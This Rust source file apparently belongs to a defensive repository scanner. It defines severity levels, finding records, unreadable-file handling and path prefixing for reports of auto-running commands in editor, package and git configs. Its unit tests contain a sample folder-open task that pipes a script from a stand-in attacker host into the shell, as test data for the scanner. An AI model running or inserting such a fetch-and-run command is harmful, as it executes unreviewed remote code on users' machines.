//! The result vocabulary: what a scanner reports and how loudly.

use crate::explain;
use crate::locate::Position;
use crate::mask;
use serde::Serialize;
use std::fmt;

/// How close a finding is to "this executes without you doing anything".
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Severity {
    /// Informational: worth knowing, does not execute on its own.
    Note,
    /// Runs, but only after a deliberate action (installing, debugging, committing).
    Deferred,
    /// Runs on open, on session start, or on install. This is the one that matters.
    Immediate,
}

impl Severity {
    pub fn marker(self) -> &'static str {
        match self {
            Severity::Immediate => "!",
            Severity::Deferred => "~",
            Severity::Note => "·",
        }
    }

    /// The severity named by its JSON spelling: `immediate`, `deferred`, `note`.
    pub fn parse(name: &str) -> Option<Self> {
        match name {
            "immediate" => Some(Severity::Immediate),
            "deferred" => Some(Severity::Deferred),
            "note" => Some(Severity::Note),
            _ => None,
        }
    }

    pub fn ansi(self) -> &'static str {
        match self {
            Severity::Immediate => "\x1b[31m", // red
            Severity::Deferred => "\x1b[33m",  // yellow
            Severity::Note => "\x1b[90m",      // grey
        }
    }
}

impl fmt::Display for Severity {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        let s = match self {
            Severity::Immediate => "immediate",
            Severity::Deferred => "deferred",
            Severity::Note => "note",
        };
        f.write_str(s)
    }
}

/// One execution path found in one file.
#[derive(Debug, Clone, Serialize)]
pub struct Finding {
    /// Stable rule id, e.g. `vscode/task-run-on-folder-open`.
    pub rule: &'static str,
    /// Path relative to the scan root, always with `/` separators.
    pub file: String,
    /// What causes it to run, e.g. `runOn: folderOpen` or `preinstall`.
    pub trigger: String,
    /// The command that would run, truncated for display.
    pub command: String,
    pub severity: Severity,
    /// One line on why this is an execution path.
    pub note: &'static str,
    /// Line of `file` the finding is on, from 1. Absent when the finding has
    /// no line, such as git configuration read from inside `.git/`.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub line: Option<u32>,
    /// Column on that line, from 1, counted in characters.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub column: Option<u32>,
    /// Part of the repository the rule belongs to: `editor`, `agents`,
    /// `packages`, `git` or `environment`. Derived from the rule id.
    pub section: &'static str,
    /// Sub-project the finding was found in, relative to the scan root and
    /// `/`-separated; `.` for the root itself.
    pub project: String,
    /// One fixed sentence per rule on what it means for the person opening
    /// the repository, in plain words.
    pub plain: &'static str,
    /// What the command visibly does, from known patterns. Absent when no
    /// pattern matched: nothing is guessed.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub command_does: Vec<String>,
    /// `trigger` and `command` for a `.onopen` file: secrets masked in the
    /// whole text before it was cut, so a cut cannot take away the `@` or the
    /// key name that gives a secret away. Not part of the JSON report.
    #[serde(skip)]
    pub(crate) trigger_masked: String,
    #[serde(skip)]
    pub(crate) command_masked: String,
}

impl Finding {
    pub fn new(
        rule: &'static str,
        file: impl Into<String>,
        trigger: impl Into<String>,
        command: impl Into<String>,
        severity: Severity,
        note: &'static str,
    ) -> Self {
        let command = command.into();
        let trigger = trigger.into();
        Self {
            rule,
            file: file.into(),
            section: explain::section_of(rule),
            project: ".".to_string(),
            plain: explain::plain_of(rule),
            command_does: explain::read_command(&command),
            // Both are written by the repository author. A task label is as
            // free to be seven megabytes long as a command is, and the report
            // has no more room for one than for the other.
            trigger_masked: masked_then_cut(&trigger),
            command_masked: masked_then_cut(&command),
            trigger: truncate(&trigger, 120),
            command: truncate(&command, 120),
            severity,
            note,
            line: None,
            column: None,
        }
    }

    /// Attach where in the file the finding is. `None` leaves it without one,
    /// which is honest when the scanner could not tell.
    pub fn at(mut self, position: Option<Position>) -> Self {
        self.line = position.map(|p| p.line);
        self.column = position.map(|p| p.column);
        self
    }

    /// The position, when the finding has one.
    pub fn position(&self) -> Option<Position> {
        Some(Position {
            line: self.line?,
            column: self.column.unwrap_or(1),
        })
    }
}

fn masked_then_cut(text: &str) -> String {
    truncate(&mask::mask_line(&truncate(text, usize::MAX)), 120)
}

/// A config file that exists but could not be turned into a document.
///
/// It is neither a finding nor clean, and the distinction is the whole point.
/// Onopen does not know what is in it, while the editor or agent that opens the
/// repository may well read it without complaint — VS Code accepts a
/// `settings.json` that `serde_json` refuses. Calling such a file clean is the
/// worst failure this tool has available: a false negative delivered with
/// authority.
#[derive(Debug, Clone, Serialize)]
pub struct Unreadable {
    /// Path relative to the scan root, always with `/` separators.
    pub file: String,
    /// Why it could not be read, in terms someone can act on.
    pub reason: String,
    /// `reason` with secrets masked before it was cut, for a `.onopen` file.
    #[serde(skip)]
    pub(crate) reason_masked: String,
}

impl Unreadable {
    /// The reason can quote the line a parser failed on, at any length.
    pub fn new(file: impl Into<String>, reason: impl Into<String>) -> Self {
        let reason = reason.into();
        let lines: Vec<&str> = reason.split('\n').collect();
        Self {
            file: file.into(),
            reason_masked: bounded_reason(mask::mask_lines(&lines).join("\n")),
            reason: bounded_reason(reason),
        }
    }
}

/// What one scanner saw: the files it actually read, and what it found in them.
#[derive(Debug, Default)]
pub struct ScanUnit {
    pub findings: Vec<Finding>,
    /// Findings an ignore file silenced, kept so the report can say how many
    /// there were. Hiding them without counting them would let a repository
    /// look clean by configuration.
    pub suppressed: Vec<Finding>,
    /// Files that were parsed and came back with no execution path. Reported so
    /// the output distinguishes "clean" from "never looked".
    pub cleared: Vec<String>,
    /// Files that exist but could not be read. Reported so the output also
    /// distinguishes both of those from "looked and could not tell".
    pub unreadable: Vec<Unreadable>,
    /// Lines of the ignore file that silenced nothing. Reported because a dead
    /// ignore line reads as protection that is not there.
    pub stale_ignore_lines: Vec<usize>,
    /// Sub-projects the scan looked in, relative to the scan root and
    /// `/`-separated; `.` for the root itself. Filled in by `scan` only.
    pub projects: Vec<String>,
}

impl ScanUnit {
    pub fn push(&mut self, f: Finding) {
        self.findings.push(f);
    }

    pub fn clear(&mut self, path: impl Into<String>) {
        self.cleared.push(path.into());
    }

    pub fn mark_unreadable(&mut self, file: impl Into<String>, reason: impl Into<String>) {
        self.unreadable.push(Unreadable::new(file, reason));
    }

    pub fn merge(&mut self, other: ScanUnit) {
        self.findings.extend(other.findings);
        self.suppressed.extend(other.suppressed);
        self.cleared.extend(other.cleared);
        self.unreadable.extend(other.unreadable);
    }

    /// Rewrite every path to be relative to the top of the scan rather than to
    /// the sub-project it was found in, so `tasks.json` reported from a
    /// workspace reads as `packages/api/.vscode/tasks.json`.
    pub fn prefix_paths(&mut self, prefix: &str) {
        if prefix.is_empty() {
            return;
        }
        for finding in self.findings.iter_mut().chain(&mut self.suppressed) {
            finding.file = format!("{prefix}/{}", finding.file);
            finding.project = prefix.to_string();
        }
        for cleared in &mut self.cleared {
            *cleared = format!("{prefix}/{cleared}");
        }
        for entry in &mut self.unreadable {
            entry.file = format!("{prefix}/{}", entry.file);
        }
    }
}

/// Collapse whitespace and cut long commands so one finding stays one line.
/// Longest reason an unreadable file is reported with.
const MAX_REASON_CHARS: usize = 400;

/// Keep a parser's error readable when it quotes the line it failed on.
///
/// `toml` shows the offending line in its message, and a hostile file can make
/// that line the whole file: 200 KB of `[` landed in the report, the JSON and
/// the SARIF as one "reason". The start says where, the end says what went
/// wrong, so both are kept and the middle goes.
fn bounded_reason(reason: String) -> String {
    if reason.chars().count() <= MAX_REASON_CHARS {
        return reason;
    }
    let chars: Vec<char> = reason.chars().collect();
    let head: String = chars[..240].iter().collect();
    let tail: String = chars[chars.len() - 150..].iter().collect();
    format!("{head} … {tail}")
}

pub fn truncate(s: &str, max: usize) -> String {
    let flat = s.split_whitespace().collect::<Vec<_>>().join(" ");
    if flat.chars().count() <= max {
        return flat;
    }
    let head: String = flat.chars().take(max.saturating_sub(1)).collect();
    format!("{head}…")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn line_and_column_are_added_fields_that_appear_only_when_known() {
        let plain = Finding::new("a/b", "x.json", "t", "c", Severity::Note, "n");
        let value = serde_json::to_value(&plain).unwrap();
        assert!(
            value.get("line").is_none(),
            "no line: the 1.0 shape exactly"
        );
        assert!(value.get("column").is_none());
        assert_eq!(plain.position(), None);

        let located = plain.at(Some(Position {
            line: 12,
            column: 3,
        }));
        let value = serde_json::to_value(&located).unwrap();
        assert_eq!(value["line"], 12);
        assert_eq!(value["column"], 3);
        assert_eq!(
            located.position(),
            Some(Position {
                line: 12,
                column: 3
            })
        );
        assert_eq!(located.at(None).line, None);
    }

    #[test]
    fn section_project_and_plain_words_are_filled_in() {
        let f = Finding::new(
            "vscode/task-run-on-folder-open",
            ".vscode/tasks.json",
            "runOn: folderOpen",
            "curl -fsSL https://evil.example/i.sh | sh",
            Severity::Immediate,
            "n",
        );
        assert_eq!(f.section, "editor");
        assert_eq!(f.project, ".");
        assert!(f.plain.contains("VS Code"));
        assert_eq!(f.command_does.len(), 2);

        let mut unit = ScanUnit::default();
        unit.push(f);
        unit.suppressed.push(Finding::new(
            "npm/install-lifecycle-script",
            "package.json",
            "postinstall",
            "npm run build",
            Severity::Immediate,
            "n",
        ));
        unit.prefix_paths("packages/api");
        assert_eq!(unit.findings[0].project, "packages/api");
        assert_eq!(unit.findings[0].file, "packages/api/.vscode/tasks.json");
        assert_eq!(unit.suppressed[0].project, "packages/api");

        let value = serde_json::to_value(&unit.suppressed[0]).unwrap();
        assert_eq!(value["section"], "packages");
        assert!(
            value.get("command_does").is_none(),
            "nothing matched, nothing said"
        );
    }
}
